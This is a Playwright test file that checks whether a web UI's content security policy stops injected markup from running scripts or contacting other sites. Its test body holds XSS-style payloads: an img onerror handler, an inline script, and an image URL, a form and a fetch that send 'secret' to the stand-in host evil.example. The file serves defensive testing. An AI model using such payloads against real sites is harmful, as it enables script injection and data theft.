import { expect, test } from "@playwright/test";

import { fakeApi } from "./fake-api";

// The screens quote what a diagnosed target answered. Should such text ever become markup in a
// page, the content security policy (server/webui_csp.txt) keeps it from running or calling out.
// Playwright's own `test` is used here: the one of fake-api.ts fails on any refusal.
test("markup slipped into a page neither runs a script nor calls another site", async ({ page }) => {
  await fakeApi(page, (call) => (call.path === "/auth/status" ? { json: { initialized: true } } : { json: {} }), {
    signedIn: false,
  });
  const outside: string[] = [];
  await page.route(/evil\.example/, (route) => {
    outside.push(route.request().url());
    return route.abort();
  });
  await page.goto("/login/");
  await expect(page.getByRole("button", { name: "로그인", exact: true })).toBeVisible();
  const refused = await page.evaluate(async () => {
    const directives: string[] = [];
    document.addEventListener("securitypolicyviolation", (event) => directives.push(event.effectiveDirective));
    const slipped = document.createElement("div");
    slipped.innerHTML =
      '<img src="data:," onerror="window.ran = 1"><img src="https://evil.example/p.png?d=secret">' +
      '<form action="https://evil.example/f"><input name="d" value="secret"></form>';
    document.body.append(slipped);
    const script = document.createElement("script");
    script.textContent = "window.ran = 2";
    document.body.append(script);
    slipped.querySelector("form")?.submit();
    await fetch("https://evil.example/x").catch(() => undefined);
    await new Promise((done) => setTimeout(done, 300));
    return directives;
  });
  expect(new Set(refused)).toEqual(
    new Set(["script-src-attr", "script-src-elem", "img-src", "form-action", "connect-src"]),
  );
  expect(await page.evaluate(() => (window as { ran?: number }).ran)).toBeUndefined();
  expect(outside).toEqual([]);
});
